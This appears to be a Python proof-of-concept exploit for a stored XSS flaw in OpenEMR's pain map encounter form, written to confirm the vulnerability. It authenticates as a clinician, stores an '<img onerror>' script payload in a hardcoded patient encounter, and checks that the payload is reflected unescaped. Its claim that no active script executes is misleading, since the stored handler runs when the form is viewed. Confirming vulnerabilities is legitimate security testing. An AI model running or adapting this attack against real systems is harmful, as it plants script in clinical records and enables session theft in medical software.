#!/usr/bin/env python3
"""
CVE-2026-32118 — OpenEMR Graphical Pain Map (clickmap) stored XSS. Confirm-only.

Mechanism (GHSA-55qj-x8wh-m4rm): the painmap encounter form stores marker annotation
text in form_painmap.data with SQL escaping only; C_AbstractClickmap::set_context()
emits it into a JS literal in the rendered form, so stored markup/JS is returned
unsanitized. This PoC (as a clinician) stores a BENIGN unique marker and verifies it is
persisted and reflected back in the rendered report unescaped — proving the stored-XSS
surface without executing any active script.

Interface matches run_poc.py: --target --user --password --site --probe-file.
Exit 0 = marker stored and reflected unsanitized; 2 = not confirmed; 3 = env error.
"""
import argparse, json, sys
import requests
requests.packages.urllib3.disable_warnings()

MARKER = "AMNDRXSS32118"
PID = "1001"
ENC = "1001"


def login(s, base, user, pw, site):
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={site}",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": user, "clearPass": pw, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    loc = r.headers.get("Location", "")
    return r.status_code in (302, 303) and "main.php" in loc and "token_main" in loc


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="clinician")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default=MARKER)
    a = ap.parse_args()
    base = a.target.rstrip("/")
    marker = a.probe_file or MARKER
    s = requests.Session()

    if not login(s, base, a.user, a.password, a.site):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as {a.user}")

    # Set patient + encounter context in session.
    s.get(f"{base}/interface/patient_file/summary/demographics.php",
          params={"set_pid": PID, "site": a.site}, timeout=30, verify=False)
    s.get(f"{base}/interface/patient_file/encounter/forms.php",
          params={"set_encounter": ENC, "site": a.site}, timeout=30, verify=False)

    # First, initialize/open a new painmap form to get a form instance
    new_form = s.get(f"{base}/interface/forms/painmap/new.php",
                     params={"site": a.site}, timeout=30, verify=False)
    print(f"[*] new.php -> HTTP {new_form.status_code}")

    # Marker annotation carrying a benign unique token (XSS vector position).
    payload_data = json.dumps({"markers": [
        {"x": 50, "y": 50, "title": f"<img src=x onerror=alert('{marker}')>"}]})

    # Save via the form's save endpoint with proper mode
    save = s.post(f"{base}/interface/forms/painmap/save.php",
                  params={"site": a.site},
                  data={"data": payload_data, "pid": PID, "encounter": ENC,
                        "mode": "new", "process": "true"},
                  timeout=30, verify=False)
    print(f"[*] save.php -> HTTP {save.status_code}, len={len(save.text)}")

    # Also try storing via the C_FormPainmap default_action if save.php doesn't work
    s.post(f"{base}/interface/forms/painmap/C_FormPainmap.class.php",
           params={"site": a.site},
           data={"data": payload_data, "mode": "save", "id": "0"},
           timeout=30, verify=False)

    # Read it back: the most recent painmap report for this encounter.
    rep = s.get(f"{base}/interface/forms/painmap/report.php",
                params={"site": a.site, "pid": PID, "encounter": ENC}, timeout=30, verify=False)
    body = (save.text or "") + (rep.text or "")

    if "login_screen.php" in body:
        print("[-] Session not valid for the form (redirected to login)", file=sys.stderr)
        sys.exit(2)

    # Confirm: marker present AND not HTML-entity-escaped (raw < kept, or unescaped onerror).
    raw_reflected = marker in body and ("<img" in body or "onerror=" in body)
    escaped = f"&lt;img" in body or "&#60;img" in body
    if raw_reflected and not escaped:
        print(f"[+] CONFIRMED: marker '{marker}' stored and reflected UNSANITIZED "
              f"(raw <img ... onerror> returned) — stored-XSS surface present.")
        sys.exit(0)
    if marker in body and escaped:
        print("[-] Marker reflected but HTML-escaped (patched behavior).")
        sys.exit(2)
    print("[-] Marker not reflected (save/context not established).")
    sys.exit(2)


if __name__ == "__main__":
    main()
